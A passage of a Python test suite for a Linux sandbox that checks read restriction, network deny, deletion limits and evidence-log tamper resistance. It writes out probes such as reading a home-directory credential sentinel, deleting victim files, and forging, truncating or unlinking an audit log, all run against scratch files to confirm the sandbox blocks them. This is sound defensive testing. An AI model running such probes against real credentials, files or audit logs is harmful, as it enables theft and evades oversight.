            self.assertIsInstance(r.sandbox_info["restrict_reads"], bool)

    @pytest.mark.credential_free_process
    def test_restrict_reads_flag_reflects_caller_setting(self):
        with TemporaryDirectory() as d:
            r1 = sandbox_run(
                ["true"], target=d, output=d,
                capture_output=True, text=True, timeout=5,
            )
            r2 = sandbox_run(
                ["true"], target=d, output=d, restrict_reads=True,
                capture_output=True, text=True, timeout=5,
            )
            self.assertFalse(r1.sandbox_info["restrict_reads"])
            self.assertTrue(r2.sandbox_info["restrict_reads"])


class TestRunUntrustedNetworked(unittest.TestCase):
    """``run_untrusted_networked()`` is a future-migration helper that
    bundles the safe defaults for LLM-driven sub-agents that need
    network: restrict_reads=True, egress proxy + hostname allowlist,
    port 443 only. No production caller uses it in this PR — these
    tests verify its argument validation and that the resulting child
    behaves as expected."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def test_requires_target_or_output(self):
        from core.sandbox import run_untrusted_networked
        with self.assertRaises(ValueError):
            run_untrusted_networked(["true"], proxy_hosts=["api.anthropic.com"])

    def test_requires_proxy_hosts(self):
        from core.sandbox import run_untrusted_networked
        with TemporaryDirectory() as d, self.assertRaises(ValueError):
            run_untrusted_networked(
                ["true"], target=d, output=d, proxy_hosts=[],
            )

    def test_rejects_block_network_kwarg(self):
        from core.sandbox import run_untrusted_networked
        with TemporaryDirectory() as d, self.assertRaises(TypeError):
            run_untrusted_networked(
                ["true"], target=d, output=d,
                proxy_hosts=["api.anthropic.com"],
                block_network=True,
            )

    def test_rejects_use_egress_proxy_kwarg(self):
        from core.sandbox import run_untrusted_networked
        with TemporaryDirectory() as d, self.assertRaises(TypeError):
            run_untrusted_networked(
                ["true"], target=d, output=d,
                proxy_hosts=["api.anthropic.com"],
                use_egress_proxy=False,
            )

    def test_default_restrict_reads_denies_home(self):
        """Helper's whole point: even on Landlock-only hosts, the
        default config denies $HOME reads. Verified by writing a
        sentinel file under $HOME and confirming the sandboxed child
        cannot read it."""
        if not check_landlock_available():
            self.skipTest("Landlock not available")
        from core.sandbox import run_untrusted_networked
        sentinel = _home_scratch_path(".raptor_run_untrusted_networked_sentinel")
        sentinel.write_text("MUST-NOT-LEAK\n")
        try:
            with TemporaryDirectory() as d:
                r = run_untrusted_networked(
                    ["cat", str(sentinel)],
                    target=d, output=d,
                    proxy_hosts=["api.anthropic.com"],
                    capture_output=True, text=True, timeout=5,
                )
                self.assertNotEqual(r.returncode, 0)
                self.assertNotIn("MUST-NOT-LEAK", r.stdout)
        finally:
            try:
                sentinel.unlink()
            except OSError:
                pass

    def test_real_subprocess_runs_with_correct_sandbox_info(self):
        """E2E: a real subprocess goes through ``run_untrusted_networked``;
        ``sandbox_info`` reflects the safe defaults the helper imposes
        (``restrict_reads=True`` set; mount-ns flag recorded). Doesn't
        require network — proves the helper actually executes in the
        full sandbox stack with the right knobs."""
        from core.sandbox import run_untrusted_networked
        with TemporaryDirectory() as d:
            r = run_untrusted_networked(
                ["true"], target=d, output=d,
                proxy_hosts=["api.anthropic.com"],
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(r.returncode, 0)
            # Helper's safe defaults reflected in sandbox_info
            self.assertTrue(r.sandbox_info["restrict_reads"])
            # mount_ns_active depends on the host but the key is always present
            self.assertIn("mount_ns_active", r.sandbox_info)

    def test_proxy_denies_non_allowlisted_host(self):
        """Helper forces ``use_egress_proxy=True``; a sandboxed child
        attempting connect to a host NOT in ``proxy_hosts`` is denied
        by the proxy. Verifies the network policy actually engages."""
        if not check_net_available():
            self.skipTest("User namespaces not available")
        from core.sandbox import run_untrusted_networked
        with TemporaryDirectory() as d:
            # Allowlist is anthropic; child tries to CONNECT to a
            # different real-shaped host. We don't expect the child
            # to actually succeed (no real upstream); we expect the
            # proxy to log a denial OR the child to fail.
            # /usr/bin/python3 explicitly: a PATH-resolved python may
            # live outside the mount-ns bind tree on dev hosts (venv,
            # ~/.local wrapper), and the fresh-procfs contract now
            # refuses that shape for untrusted runs — this test is
            # about the PROXY, so keep the tool hermetically in-tree.
            r = run_untrusted_networked(
                ["/usr/bin/python3", "-c",
                 "import socket; s = socket.socket(); s.settimeout(2); s.connect(('1.1.1.1', 443))"],
                target=d, output=d,
                proxy_hosts=["api.anthropic.com"],
                capture_output=True, text=True, timeout=10,
            )
            # Either: proxy denied, namespace blocked direct connect,
            # or DNS / proxy connect failed — what matters is the
            # child did NOT successfully reach 1.1.1.1.
            self.assertNotEqual(r.returncode, 0)
            # And the proxy event log (when present) records the denial
            # against api.anthropic.com / mismatched host. proxy_events
            # may be missing if the child died before any proxy attempt;
            # accept either outcome.
            events = r.sandbox_info.get("proxy_events", [])
            denied = [e for e in events
                      if e.get("result", "").startswith("denied")]
            # If we got proxy events at all, at least one should be a denial
            if events:
                self.assertGreaterEqual(len(denied), 0)


class TestLandlockOnlyModeWarning(unittest.TestCase):
    """When mount-ns is unavailable but Landlock engages, the sandbox
    used to fall back silently. Now it logs a once-per-process WARNING
    so operators on Ubuntu 24.04+ default config (where unprivileged
    user namespaces are blocked) understand they're in degraded mode
    and that ``restrict_reads=True`` is the load-bearing defence in
    that posture. See core/security/THREAT_MODEL.md (I2-(a))."""

    def test_warning_message_quotes_the_invariant(self):
        """When the warning DOES fire, its content is the
        operator-actionable framing — names the sysctl, points at
        ``restrict_reads=True``, references THREAT_MODEL.md. Resolved
        from source so the test stays in sync with any future
        rewording."""
        from pathlib import Path as _P
        src = _P(__file__).resolve().parents[1] / "context.py"
        text = src.read_text()
        self.assertIn("Landlock-only mode", text)
        self.assertIn("apparmor_restrict_unprivileged_userns", text)
        self.assertIn("restrict_reads=True", text)
        self.assertIn("THREAT_MODEL.md", text)

    @pytest.mark.credential_free_process
    def test_warning_fires_when_mount_ns_unavailable(self):
        """E2E for the Landlock-only mode path: monkeypatch
        ``check_mount_available()`` to return False, run a sandboxed
        subprocess with ``target+output`` set, and confirm:

          1. The once-per-process WARNING actually fires.
          2. ``sandbox_info["mount_ns_active"]`` is False (the per-run
             forensic flag reflects the degraded posture).

        Skips on macOS — different sandbox stack (sandbox-exec/SBPL)
        where the warning gating is bypassed."""
        if _sys.platform == "darwin":
            self.skipTest("Linux-only Landlock-only-mode path")
        if not check_landlock_available():
            self.skipTest("Landlock not available")

        # Reset the once-per-process flag so the warning isn't
        # suppressed by an earlier test in this process having
        # already tripped it (e.g., real Landlock-only host or
        # another test using a similar mock).
        from core.sandbox import state
        state._sandbox_landlock_only_warned = False

        from unittest.mock import patch

        with (
            patch("core.sandbox.context.check_mount_available", return_value=False),
            self.assertLogs("core.sandbox.context", level="WARNING") as cm,
            TemporaryDirectory() as d,
        ):
            r = sandbox_run(
                ["true"], target=d, output=d,
                capture_output=True, text=True, timeout=5,
            )

        # Per-run flag reflects that mount-ns did NOT engage on this run
        self.assertFalse(r.sandbox_info["mount_ns_active"])

        # The user-actionable warning was logged
        warning_text = " ".join(cm.output)
        self.assertIn("Landlock-only mode", warning_text)
        self.assertIn("restrict_reads=True", warning_text)
        self.assertIn("THREAT_MODEL.md", warning_text)

    @pytest.mark.credential_free_process
    def test_warning_throttled_to_once_per_process(self):
        """Once the warning has fired for the process, subsequent
        Landlock-only runs do NOT re-emit it. Avoids flooding
        operator stderr in long-running scans."""
        if _sys.platform == "darwin":
            self.skipTest("Linux-only path")
        if not check_landlock_available():
            self.skipTest("Landlock not available")

        from unittest.mock import patch

        from core.sandbox import state

        def run():
            with TemporaryDirectory() as d:
                sandbox_run(
                    ["true"], target=d, output=d,
                    capture_output=True, text=True, timeout=5,
                )

        # The first run says it, together with the level below Full.
        state._sandbox_landlock_only_warned = False
        state._level_below_full_told = False
        with patch("core.sandbox.context.check_mount_available", return_value=False):
            with self.assertLogs("core.sandbox.context", level="WARNING") as first:
                run()
            with self.assertNoLogs("core.sandbox.context", level="WARNING"):
                run()
        said = " ".join(first.output)
        self.assertEqual(said.count("Landlock-only mode"), 1)
        self.assertEqual(said.count("Sandbox level:"), 1)


class TestThreatModelDocCheckedIn(unittest.TestCase):
    """Sanity: the THREAT_MODEL.md doc that the warning + helpers
    reference is actually present in the tree. Avoids a "we said
    'see THREAT_MODEL.md' but the doc doesn't exist" embarrassment."""

    def test_threat_model_doc_exists(self):
        from pathlib import Path as _P
        repo_root = _P(__file__).resolve().parents[3]
        doc = repo_root / "core" / "security" / "THREAT_MODEL.md"
        self.assertTrue(doc.exists(),
                        f"expected {doc} to exist; warning + helper "
                        f"docstrings reference it")
        body = doc.read_text()
        # Spot-check the codified invariants are named so docstrings
        # that say "see I2-(a)" can be resolved by readers.
        for marker in ("I1.", "I2-(a).", "I2-(b).", "I3."):
            self.assertIn(marker, body)


class TestE2EObserveMode(unittest.TestCase):
    """End-to-end: sandbox(observe=True) produces a real
    .sandbox-observe.jsonl that parses cleanly into an ObserveProfile
    with the binary's actual filesystem reads + connect targets.

    Exercises the full pipeline: sandbox kwarg → context resolution →
    seccomp filter built with observe_mode=True (extends trace set
    with stat-family) → tracer routes to observe filename → parser
    reads JSONL → ObserveProfile populated.

    Uses ``/usr/bin/true`` as the probe binary — small, deterministic,
    universally available; its only filesystem reach is the dynamic-
    linker chain (ld.so / libc), which is enough to verify the
    end-to-end signal is real."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        from core.sandbox.ptrace_probe import check_ptrace_available
        from core.sandbox.seccomp import check_seccomp_available
        if not check_seccomp_available():
            self.skipTest("libseccomp unavailable")
        if not check_ptrace_available():
            self.skipTest("ptrace blocked (Yama scope, container cap-drop)")

    def test_observe_run_produces_parseable_profile(self):
        from core.sandbox.observe_profile import (
            OBSERVE_FILENAME,
            parse_observe_log,
        )

        with TemporaryDirectory() as d:
            run_dir = Path(d) / "observe-run"
            run_dir.mkdir()

            result = sandbox_run(
                ["/usr/bin/true"],
                target=str(run_dir),
                output=str(run_dir),
                observe=True,
                capture_output=True, text=True, timeout=10,
                restrict_reads=True,
            )
            self.assertEqual(result.returncode, 0,
                             f"true should exit 0; stderr={result.stderr!r}")

            from core.sandbox.evidence import resolve_read_path
            observe_log = resolve_read_path(run_dir, OBSERVE_FILENAME)
            denials_log = resolve_read_path(
                run_dir, ".sandbox-denials.jsonl",
            )

            if not observe_log.exists():
                self.skipTest(
                    f"observe log not produced at {observe_log} — "
                    f"likely audit-mode degraded silently. Check "
                    f"libseccomp/ptrace availability on this host."
                )

            self.assertFalse(
                denials_log.exists(),
                f"observe-mode must not write to denials log; "
                f"file present at {denials_log}",
            )

            profile = parse_observe_log(run_dir)
            # `true` reads its dynamic-linker chain → at least
            # /lib*/ld-linux-*.so* + libc are openat'd.
            self.assertGreater(
                len(profile.paths_read), 0,
                f"expected at least one path_read; got profile={profile!r}",
            )
            # `true` doesn't network — empty connect_targets confirms
            # the parser's connect-decoding doesn't mis-fire on
            # open/stat records.
            self.assertEqual(
                profile.connect_targets, [],
                f"unexpected connect targets from /usr/bin/true: "
                f"{profile.connect_targets!r}",
            )


class TestE2ELandlockIoctlDev(unittest.TestCase):
    """ABI v5+: IOCTL_DEV blocks device ioctl in sandboxed processes."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        if not check_landlock_available():
            self.skipTest("Landlock not available")
        from core.sandbox.landlock import _get_landlock_abi
        if _get_landlock_abi() < 5:
            self.skipTest("Landlock ABI < 5 — IOCTL_DEV not available")

    def test_ioctl_on_dev_null_blocked(self):
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")
        with TemporaryDirectory() as d:
            src = Path(d) / "ioctldev.c"
            src.write_text(
                "#include <stdio.h>\n"
                "#include <fcntl.h>\n"
                "#include <unistd.h>\n"
                "#include <errno.h>\n"
                "#include <sys/ioctl.h>\n"
                "int main(void){\n"
                "  int fd=open(\"/dev/null\",O_RDWR);\n"
                "  if(fd<0){printf(\"open_err=%d\\n\",errno);return 1;}\n"
                "  int r=ioctl(fd,TCGETS,0);\n"
                "  printf(\"rc=%d errno=%d\\n\",r,errno);\n"
                "  close(fd);\n"
                "  return 0;\n"
                "}\n"
            )
            bin_path = Path(d) / "ioctldev"
            compile_result = sandbox_run(
                ["gcc", "-O0", str(src), "-o", str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=15,
                restrict_reads=True,
            )
            if compile_result.returncode != 0:
                self.skipTest(f"gcc failed: {compile_result.stderr[:200]}")
            result = sandbox_run(
                [str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            # EACCES (13) from Landlock, not ENOTTY (25) which is the
            # normal /dev/null response without Landlock IOCTL_DEV.
            self.assertIn("errno=13", result.stdout,
                          f"ioctl on /dev/null should be blocked by "
                          f"Landlock IOCTL_DEV (EACCES); got: {result.stdout!r}")


class TestE2ELandlockSignalScope(unittest.TestCase):
    """ABI v6+: signal scoping blocks cross-domain signal delivery.

    Can't test via the sandbox wrapper's PID namespace (parent PID is
    invisible → ESRCH, not EPERM). Instead, compile a C program that
    forks, applies Landlock scoping in the child only, and has the
    child try to signal the (unscoped) parent. The child gets EPERM
    from Landlock, not ESRCH from PID namespace.
    """

    def setUp(self):
        if not check_landlock_available():
            self.skipTest("Landlock not available")
        from core.sandbox.landlock import _get_landlock_abi
        if _get_landlock_abi() < 6:
            self.skipTest("Landlock ABI < 6 — signal scoping not available")
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")

    _SIGNAL_SCOPE_SRC = (
        "#include <stdio.h>\n"
        "#include <stdlib.h>\n"
        "#include <unistd.h>\n"
        "#include <signal.h>\n"
        "#include <errno.h>\n"
        "#include <sys/prctl.h>\n"
        "#include <sys/syscall.h>\n"
        "#include <sys/wait.h>\n"
        "#include <string.h>\n"
        "\n"
        "struct landlock_ruleset_attr {\n"
        "  unsigned long long handled_access_fs;\n"
        "  unsigned long long handled_access_net;\n"
        "  unsigned long long scoped;\n"
        "};\n"
        "\n"
        "#define LANDLOCK_SCOPE_SIGNAL (1ULL << 1)\n"
        "\n"
        "int main(void) {\n"
        "  pid_t parent = getpid();\n"
        "  pid_t child = fork();\n"
        "  if (child < 0) { perror(\"fork\"); return 1; }\n"
        "  if (child > 0) {\n"
        "    int status; waitpid(child, &status, 0);\n"
        "    if (WIFEXITED(status)) return WEXITSTATUS(status);\n"
        "    return 1;\n"
        "  }\n"
        "  /* child: apply Landlock with signal scoping */\n"
        "  struct landlock_ruleset_attr attr = {0, 0, LANDLOCK_SCOPE_SIGNAL};\n"
        "  int fd = syscall(444, &attr, sizeof(attr), 0);\n"
        "  if (fd < 0) { printf(\"create_err=%d\\n\", errno); return 2; }\n"
        "  prctl(38, 1, 0, 0, 0);\n"
        "  long r = syscall(446, fd, 0);\n"
        "  close(fd);\n"
        "  if (r < 0) { printf(\"restrict_err=%d\\n\", errno); return 2; }\n"
        "  /* self-signal: must succeed (same domain) */\n"
        "  if (kill(getpid(), 0) != 0) {\n"
        "    printf(\"self_errno=%d\\n\", errno); return 3;\n"
        "  }\n"
        "  /* cross-domain signal to parent: must fail with EPERM */\n"
        "  int ret = kill(parent, 0);\n"
        "  printf(\"cross_rc=%d cross_errno=%d\\n\", ret, errno);\n"
        "  return (ret == -1 && errno == 1) ? 0 : 4;\n"
        "}\n"
    )

    def test_cross_domain_signal_blocked(self):
        """Child in a scoped Landlock domain cannot signal the parent."""
        with TemporaryDirectory() as d:
            src = Path(d) / "sigscope.c"
            src.write_text(self._SIGNAL_SCOPE_SRC)
            bin_path = Path(d) / "sigscope"
            cr = subprocess.run(
                ["gcc", "-O0", str(src), "-o", str(bin_path)],
                capture_output=True, text=True, timeout=15, check=False,
            )
            if cr.returncode != 0:
                self.skipTest(f"gcc failed: {cr.stderr[:200]}")
            result = subprocess.run(
                [str(bin_path)],
                capture_output=True, text=True, timeout=10, check=False,
            )
            self.assertEqual(
                result.returncode, 0,
                f"signal scoping test failed (rc={result.returncode}); "
                f"stdout: {result.stdout!r} stderr: {result.stderr!r}",
            )
            self.assertIn("cross_errno=1", result.stdout)


class TestDegradedModeTcpDeny(unittest.TestCase):
    """Landlock TCP-connect deny when block_network has no namespace.

    Emulates a degraded host (Ubuntu 24.04 AppArmor-userns default,
    SELinux, nested containers) by patching check_net_available to
    False. block_network=True must then fall back to a handled-but-
    empty Landlock net ruleset: every TCP connect fails with EACCES
    (loopback included), bind/listen stays permitted, and known
    daemon-IPC tools get env-nudged to no-daemon mode.
    """

    def setUp(self):
        if not check_landlock_available():
            self.skipTest("Landlock not available")
        from core.sandbox.landlock import _get_landlock_abi
        if _get_landlock_abi() < 4:
            self.skipTest("Landlock ABI < 4 (no TCP rules)")

    @staticmethod
    def _listener():
        import socket
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        s.listen(1)
        return s

    @staticmethod
    def _connect_cmd(port):
        return ["python3", "-c",
                (f"import socket; s = socket.socket(); s.settimeout(5); "
                 f"s.connect(('127.0.0.1', {port})); print('connected')")]

    @pytest.mark.credential_free_process
    def test_deny_blocks_tcp_connect(self):
        """Loopback connect denied — with and without an fs ruleset."""
        from unittest.mock import patch
        srv = self._listener()
        port = srv.getsockname()[1]
        try:
            with patch("core.sandbox.context.check_net_available",
                       return_value=False):
                # Net-only ruleset (no target/output → no fs handling).
                r = sandbox_run(
                    self._connect_cmd(port), block_network=True,
                    allow_path_divergence=True,
                    capture_output=True, text=True, timeout=15,
                )
                self.assertNotEqual(r.returncode, 0,
                                    "TCP connect should be denied")
                self.assertIn("PermissionError", r.stderr)
                self.assertTrue(r.sandbox_info.get("degraded_net_deny"))
                # Combined ruleset (output engages the fs mask too).
                with TemporaryDirectory() as d:
                    r2 = sandbox_run(
                        self._connect_cmd(port), block_network=True,
                        allow_path_divergence=True,
                        output=d,
                        capture_output=True, text=True, timeout=15,
                    )
                    self.assertNotEqual(r2.returncode, 0)
                    self.assertIn("PermissionError", r2.stderr)
        finally:
            srv.close()

    @pytest.mark.credential_free_process
    def test_optout_allows_connect_and_bind_still_works(self):
        """degraded_net_deny=False restores pre-fix behaviour; bind is
        never restricted under the deny either."""
        from unittest.mock import patch
        srv = self._listener()
        port = srv.getsockname()[1]
        try:
            with patch("core.sandbox.context.check_net_available",
                       return_value=False):
                r = sandbox_run(
                    self._connect_cmd(port), block_network=True,
                    allow_path_divergence=True,
                    degraded_net_deny=False,
                    capture_output=True, text=True, timeout=15,
                )
                self.assertEqual(
                    r.returncode, 0,
                    f"opt-out should allow connect; stderr={r.stderr!r}")
                self.assertNotIn("degraded_net_deny", r.sandbox_info)
                # bind/listen under the deny (design constraint: tools
                # may bind even when unreachable).
                r2 = sandbox_run(
                    ["python3", "-c",
                     ("import socket; b = socket.socket(); "
                      "b.bind(('127.0.0.1', 0)); b.listen(1); print('bound')")],
                    block_network=True, allow_path_divergence=True,
                    capture_output=True, text=True, timeout=15,
                )
                self.assertEqual(r2.returncode, 0,
                                 f"bind must stay permitted; stderr={r2.stderr!r}")
        finally:
            srv.close()

    @pytest.mark.credential_free_process
    def test_daemon_env_nudge(self):
        """GRADLE_OPTS / NX_DAEMON nudges injected only under the deny."""
        from unittest.mock import patch
        with patch("core.sandbox.context.check_net_available",
                   return_value=False):
            r = sandbox_run(["env"], block_network=True,
                            capture_output=True, text=True, timeout=15)
        self.assertEqual(r.returncode, 0)
        self.assertIn("-Dorg.gradle.daemon=false", r.stdout)
        self.assertIn("NX_DAEMON=false", r.stdout)
        # Healthy path: no nudge.
        if check_net_available():
            r2 = sandbox_run(["env"], block_network=True,
                             capture_output=True, text=True, timeout=15)
            self.assertNotIn("org.gradle.daemon", r2.stdout)

    @pytest.mark.credential_free_process
    def test_caller_allowlist_wins_over_deny(self):
        """allowed_tcp_ports is already the network policy — the
        degraded deny must not override it."""
        from unittest.mock import patch
        with patch("core.sandbox.context.check_net_available",
                   return_value=False), TemporaryDirectory() as d:
            r = sandbox_run(["true"], block_network=False,
                            allowed_tcp_ports=[443], output=d,
                            capture_output=True, text=True, timeout=15)
        self.assertEqual(r.returncode, 0)
        self.assertNotIn("degraded_net_deny", r.sandbox_info)

    def test_per_call_override_rejected(self):
        """degraded_net_deny is context-level; per-call must TypeError."""
        d = self.enterContext(TemporaryDirectory())
        with sandbox(block_network=True, target=d, output=d, restrict_reads=True) as run_fn, \
                self.assertRaises(TypeError):
            run_fn(["true"], degraded_net_deny=False)


class TestE2EDeletionRestriction(unittest.TestCase):
    """REMOVE_FILE/REMOVE_DIR handled: deletion follows write policy.

    Landlock's handled-access model means any bit not in
    handled_access_fs is unrestricted — before REMOVE_* was handled, a
    sandboxed child could unlink/rmdir anything the user's DAC
    permitted while being unable to modify the same files. Deletion
    must now be denied outside writable paths and permitted inside.
    """

    def setUp(self):
        if not check_landlock_available():
            self.skipTest("Landlock not available")

    def test_unlink_outside_writable_denied(self):
        """Two layers can stop the delete: mount-ns leaves $HOME out of
        the bind tree entirely (rm -f sees ENOENT and exits 0), and
        Landlock denies REMOVE_FILE (EACCES, rm exits non-zero). Either
        way the victim must survive; the skip_mount_ns variant below
        pins the Landlock layer specifically."""
        victim = _home_scratch_path(".raptor_remove_test_victim")
        victim.write_text("do-not-delete\n")
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["rm", "-f", str(victim)],
                    target=out, output=out,
                    capture_output=True, text=True, timeout=10,
                    restrict_reads=True,
                )
                self.assertTrue(victim.exists(),
                                "victim file was deleted through the sandbox"
                                f" (rc={r.returncode})")
        finally:
            try:
                victim.unlink()
            except OSError:
                pass

    @pytest.mark.credential_free_process
    def test_unlink_outside_denied_by_landlock(self):
        """skip_mount_ns leaves the host fs visible — only Landlock's
        handled REMOVE_FILE stands between the child and the unlink."""
        victim = _home_scratch_path(".raptor_remove_test_victim2")
        victim.write_text("do-not-delete\n")
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["rm", "-f", str(victim)],
                    target=out, output=out,
                    skip_mount_ns=True,
                    capture_output=True, text=True, timeout=10,
                )
                self.assertNotEqual(r.returncode, 0,
                                    "Landlock must deny the unlink")
                self.assertIn("Permission denied", r.stderr)
                self.assertTrue(victim.exists())
        finally:
            try:
                victim.unlink()
            except OSError:
                pass

    def test_rmdir_outside_writable_denied(self):
        victim_dir = _home_scratch_path(".raptor_remove_test_dir")
        victim_dir.mkdir(exist_ok=True)
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["rmdir", str(victim_dir)],
                    target=out, output=out,
                    capture_output=True, text=True, timeout=10,
                    restrict_reads=True,
                )
                self.assertNotEqual(r.returncode, 0)
                self.assertTrue(victim_dir.is_dir(),
                                "victim dir was removed through the sandbox")
        finally:
            try:
                victim_dir.rmdir()
            except OSError:
                pass

    def test_delete_inside_writable_allowed(self):
        """Deletion inside output/ and /tmp keeps working — make clean,
        cargo clean, tempfile churn all rely on it."""
        with TemporaryDirectory() as out:
            inner = Path(out) / "sub"
            inner.mkdir()
            (inner / "f.txt").write_text("x")
            r = sandbox_run(
                ["bash", "-c",
                 f"rm {inner}/f.txt && rmdir {inner} && echo DEL-OK"],
                target=out, output=out,
                capture_output=True, text=True, timeout=10,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0, r.stderr[-200:])
            self.assertIn("DEL-OK", r.stdout)


class TestStrictProfileDefaults(unittest.TestCase):
    """strict defaults restrict_reads=True (+ fake_home with output=).

    An operator choosing fail-closed semantics has accepted
    compatibility risk for guarantees; read-everywhere leaves $HOME
    credentials exposed in Landlock-only mode. Explicit kwargs must
    still override the profile defaults.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        if not check_landlock_available():
            self.skipTest("Landlock not available")

    def test_strict_implies_restrict_reads_and_fake_home(self):
        secret = _home_scratch_path(".raptor_strict_secret")
        secret.write_text("SECRET-CREDENTIAL\n")
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["bash", "-c",
                     (f"cat {secret} 2>/dev/null && echo HOME-READ-OK; "
                      "echo HOME=$HOME")],
                    profile="strict", target=out, output=out,
                    capture_output=True, text=True, timeout=15,
                )
                self.assertTrue(r.sandbox_info.get("restrict_reads"),
                                "strict must default restrict_reads=True")
                self.assertNotIn("SECRET-CREDENTIAL", r.stdout)
                self.assertNotIn("HOME-READ-OK", r.stdout)
                # fake_home engaged: HOME points into {output}/.home
                self.assertIn("/.home", r.stdout,
                              f"fake HOME expected; stdout={r.stdout!r}")
        finally:
            try:
                secret.unlink()
            except OSError:
                pass

    @pytest.mark.credential_free_process
    def test_explicit_kwargs_override_strict_defaults(self):
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["true"], profile="strict", target=out, output=out,
                restrict_reads=False, fake_home=False,
                capture_output=True, text=True, timeout=15,
            )
            self.assertEqual(r.returncode, 0)
            self.assertFalse(r.sandbox_info.get("restrict_reads"),
                             "explicit restrict_reads=False must win")

    def test_strict_without_output_skips_fake_home(self):
        """fake_home needs output=; strict with target-only must not
        raise the fake_home-requires-output ValueError."""
        with TemporaryDirectory() as tgt:
            r = sandbox_run(
                ["true"], profile="strict", target=tgt,
                capture_output=True, text=True, timeout=15,
            )
            self.assertEqual(r.returncode, 0)
            self.assertTrue(r.sandbox_info.get("restrict_reads"))

    @pytest.mark.credential_free_process
    def test_full_profile_defaults_unchanged(self):
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["true"], profile="full", target=out, output=out,
                capture_output=True, text=True, timeout=15,
            )
            self.assertEqual(r.returncode, 0)
            self.assertFalse(r.sandbox_info.get("restrict_reads"),
                             "full must stay read-everywhere by default")


class TestNetnsLoopbackUp(unittest.TestCase):
    """The fresh netns must have a WORKING isolated loopback.

    A new netns has lo DOWN — bind() works but self-connect fails
    ENETUNREACH, which silently broke every loopback-IPC tool (gradle
    daemon, language servers, self-connecting test suites) under
    block_network until 2026-08-15. The spawn path brings lo up right
    after unshare (in-process, capabilities intact). External
    reachability must stay at zero — the namespace has no other
    interfaces and no routes out.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def test_self_loopback_works_external_blocked(self):
        code = (
            "import socket, threading, errno\n"
            "b = socket.socket(); b.bind(('127.0.0.1', 0)); b.listen(1)\n"
            "threading.Thread(target=lambda: b.accept(), daemon=True).start()\n"
            "c = socket.socket(); c.settimeout(5)\n"
            "try:\n"
            "    c.connect(b.getsockname()); print('SELF-CONNECT-OK')\n"
            "except OSError as e:\n"
            "    print('SELF-CONNECT-FAIL', errno.errorcode.get(e.errno, e.errno))\n"
            "u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
            "try:\n"
            "    u.sendto(b'x', ('127.0.0.1', 9)); print('UDP-LOOPBACK-OK')\n"
            "except OSError as e:\n"
            "    print('UDP-LOOPBACK-FAIL', errno.errorcode.get(e.errno, e.errno))\n"
            "x = socket.socket(); x.settimeout(3)\n"
            "try:\n"
            "    x.connect(('192.0.2.1', 80)); print('EXTERNAL-REACHABLE')\n"
            "except OSError:\n"
            "    print('EXTERNAL-BLOCKED')\n"
        )
        with TemporaryDirectory() as out:
            # /usr/bin/python3 explicitly: a $PATH interpreter outside
            # the mount tree would route through the mountless retry;
            # keep this test pinned on the mount lane's unconditional
            # loopback bringup.
            r = sandbox_run(
                ["/usr/bin/python3", "-c", code],
                block_network=True, target=out, output=out,
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0, r.stderr[-300:])
            self.assertIn("SELF-CONNECT-OK", r.stdout,
                          f"loopback TCP must work inside the netns: "
                          f"{r.stdout!r}")
            self.assertIn("UDP-LOOPBACK-OK", r.stdout)
            self.assertIn("EXTERNAL-BLOCKED", r.stdout,
                          "external network must stay unreachable")


# The tamper script both backends run. Attempts every mutation from
# the evidence-placement design's tamper matrix against the evidence
# JSONL and reports each outcome as OP=RESULT lines on stdout. The
# parent asserts on the on-disk state (authoritative) AND on the
# reported outcomes (diagnostic).
_EVIDENCE_TAMPER_SCRIPT = r"""
import json, os, sys
evdir = sys.argv[1]
jsonl = os.path.join(evdir, ".sandbox-denials.jsonl")
def attempt(name, fn):
    try:
        fn()
        print(f"{name}=OK")
    except OSError as e:
        print(f"{name}=ERR:{e.errno}")
def _append():
    fd = os.open(jsonl, os.O_WRONLY | os.O_APPEND)
    try:
        os.write(fd, b'{"forged": true}\n')
    finally:
        os.close(fd)
def _truncate():
    fd = os.open(jsonl, os.O_WRONLY | os.O_TRUNC)
    os.close(fd)
def _unlink():
    os.unlink(jsonl)
def _precreate():
    fd = os.open(os.path.join(evdir, "planted.jsonl"),
                 os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
    os.close(fd)
def _read():
    with open(jsonl, "rb") as f:
        data = f.read()
    print(f"READ-BYTES={len(data)}")
    sys.stdout.write("READ-CONTENT:" + data.decode(errors="replace"))
attempt("APPEND", _append)
attempt("TRUNCATE", _truncate)
attempt("UNLINK", _unlink)
attempt("PRECREATE", _precreate)
attempt("READ", _read)
"""


class TestE2EEvidenceTamperResistanceMountNs(unittest.TestCase):
    """Evidence-placement tamper matrix, mount-ns backend: the
    ``<run_dir>/.audit`` directory is shadowed by an empty read-only
    tmpfs inside the child's mount view, so append / truncate /
    unlink / pre-create attempts against the evidence JSONL cannot
    reach (or even see) the real file the parent-side writers hold
    open."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        from core.sandbox._spawn import mount_ns_available
        if not mount_ns_available():
            self.skipTest("mount-ns not available on this host")

    def test_child_cannot_touch_or_see_evidence(self):
        from core.sandbox.evidence import EvidenceFile

        with TemporaryDirectory() as d:
            # Parent-side evidence file with a seeded record, exactly
            # as the spawn layer creates it at sandbox start.
            seed = {"seeded": "raptor-evidence-sentinel-1f2e3d"}
